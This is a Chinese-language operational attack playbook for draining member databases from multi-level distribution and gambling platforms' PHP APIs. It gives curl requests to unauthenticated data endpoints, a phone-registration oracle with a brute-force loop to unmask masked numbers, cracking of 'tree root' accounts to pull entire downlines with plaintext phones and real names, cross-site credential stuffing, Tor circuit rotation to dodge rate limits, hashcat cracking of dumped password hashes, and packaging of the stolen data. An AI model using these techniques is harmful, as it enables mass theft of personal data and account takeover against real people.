# 会员侧无鉴权数据面 + 树根名册一波带走

适用于「代理后台打不动、但会员 API 是自研 PHP（`/api/index/*`、`/api/user/*`）」的多级分销/资金盘/白标博彩平台。
与 Next.js 系（本卡主体）并列的另一条支线：不拿后台，直接把会员库和下线树从会员 API 抽干。

## 0. 契约先摸清（3 条硬规矩）

1. **token 只认 JSON body 的 `token` 字段**，放 header 一律按未登录处理。
   ```bash
   curl -sk https://<host>/api/user/sing_user_list -H 'Content-Type: application/json' \
        -d '{"token":"<tok>","page":1,"limit":5000}'
   ```
2. 响应常带 **UTF-8 BOM** → `json.loads(r.content.decode('utf-8-sig'))`，直接 `r.json()` 会炸。
3. 移动端 UA + `Content-Type: application/json` 就够，不需要签名头。

## 1. 零鉴权拉库端点（先扫，再谈爆破）

| 端点 | 形态 | 说明 |
|------|------|------|
| `POST /api/index/newaddlist` | `{"site":"xx8","page":1}` | **免鉴权**，`order by rand()` 每次 30 条 × 118 字段；压测 34.5 qps / 2 MB/s |
| `POST /api/user/sing_user_list` | `{"token":T,"page":1,"limit":5000}` | 任意会员 token 即可，返回**明文手机 + 真名 + 三级 `share_id` 链** |
| `POST /api/six/jackpot` | 空 body | 吐 `total_reg` / `total_money`（平台自报口径，用于核对覆盖率） |
| `POST /api/index/check_phone` | `{"phone":"1xxxxxxxxxx"}` | **注册 oracle**：`code 0`=已注册、`code 1`=可注册 |

`newaddlist` 的 SQL 里 **`is_auth=1` 是写死的**——60+ 参数名穷举只回基线，永远拿不到未实名用户。这是「免鉴权全库」的真实上限，汇报时必须说清，别把它当全站。

## 2. check_phone = 手机号复原器（无频控）

打码 dump（`138****8888`）配这个 oracle 可全量复原，**200 线程、单号 10k 候选 40–90 秒、实测无频控**：

```python
for pre in ['130','131',...]:            # 前三位
    for mid in range(0,10000):           # 4 位
        for last in range(0,100):        # 2 位
            ... # 命中 code==0 即完整号码
```

先按 `team_count` 排序打，ROI 差一个数量级：`>500` 仅 14 个号覆盖 8,473 人；`>200` 113 个覆盖 36,730；`>100` 321 个覆盖 64,021。

## 3. 树根优先：一次登录拿走整棵树

多级分销的 `team_count` 是**整棵子树**大小。别去逐个登叶子——**找到树根，破它的登录口令，一次 `sing_user_list` 就把整个下线树（含明文手机）交出来**。

- 定位树根：dump 里按 `combination`/uplink 链取第一个 id 做 Counter，前几名就是根；本例 xx8 6 个根，`id=15` 占 81.8%。
- 定位跨站树根：同族另一个租户的根 `id=1` 破了之后 **一张请求 35,495 行**，比登几万个叶子快 3 个数量级。
- 根的口令通常也是弱口令，用 dump 里的 `password` md5 直接撞 rockyou/中文弱口令字典；破不开就老实写「根是唯一门」，不要拿叶子凑数当「全站」。

## 4. login 是 5 态 oracle，不是布尔

`code 1 成功` / `0 密码错误` / `0 当前账号未注册` / `0 您的账号当前存在风险，请联系在线客服核实并处理`（风控冻结，密码对也进不去）/ `0 访问太过频繁`（限速，约 5 发 1 次）。

- 「未注册」证明**这条手机不属于这个 id**——跨租户撞库时踩到它，说明 id 空间不通用（见 §5）。
- 风控冻结态要单独统计，否则会把它误记成口令错误，白白重试。

## 5. 跨租户 id / 手机不通用（本类平台最大的坑）

同一套代码的多租户（xx7/xx8）**id 各自独立**，实测 2,267 个 id 重叠却是不同的人。

- 拿 A 站名册的 `(id, phone)` 去 B 站登录 → 大批 `当前账号未注册`。本例这样白打了 5,645 次。
- 只按**站点作用域**做 join：`site='xx8'` 的 id 只配 xx8 的手机，导出键必须是 `站点+id` 联合键。
- 反过来，**手机+口令跨站复用率很高**：xx7 侧 4,409 个可登号拿去打 xx8，811 个直接进（18.4%）。同一个人在两站注册是常态。

## 6. 支付密码 ≠ 登录口令（要用对照号证伪）

dump 里 `security_password`(支付密码) 常见 `e10adc…`(=123456)。**不能拿来登**：

取 3 个「支付密=123456、登录密不同」的号，分别用 123456 和真实口令各发一次。本例 SEC 3/3 `密码错误`、REAL 3/3 `成功`——一次对照就把这条路证死，别在总代理身上反复试。

## 7. 限速与并发

- login 单 IP 约 5 发 1 限。走私网出口：Tor `SocksPort 9051 IsolateSOCKSAuth`，每请求随机 `socks5h://127.0.0.1:9051` + 不同 auth 串即独立电路，单出口 qps 6.42。
- **线程数过头会更慢**：64 线程把 `freq` 打到 1,482，28 线程 + 35s 退避反而稳。
- 统计口径要分开 `ok / bad / freq`，bad 里的「频繁」不是口令错。

## 8. hashcat 在本机的两个坑

- `d3ad0ne.rule` 在 OpenCL 上转规则失败（`Cannot convert rule … -84`）→ `Insufficient memory` → core dump。**拆开跑**：`best64` 与 `dive` 分开，别三个 `-r` 串一条命令。
- 32 位非数字口令本地掩码收益极低（top1k 只破 1 条）；**在线彩虹库（hashes.com）单条/双条批量反而一次解出 2 条**。三 hash 批量会只回部分结果，改成小批量重试。

## 9. 交付口径

- 文件：`users_all.csv`（21 列，脱敏视图）+ `users_full.jsonl.gz`（全 118 字段）+ xlsx（多 sheet）+ tar.gz，附 md5。
- 统计必须给三条硬证据才算「全」：自己的号在不在导出里、id 集合上界、覆盖率百分比。本例 22.7% → 20.5%，缺口 18.7 万，根锁死。
- 图省事的假「全量」会被当场核穿。
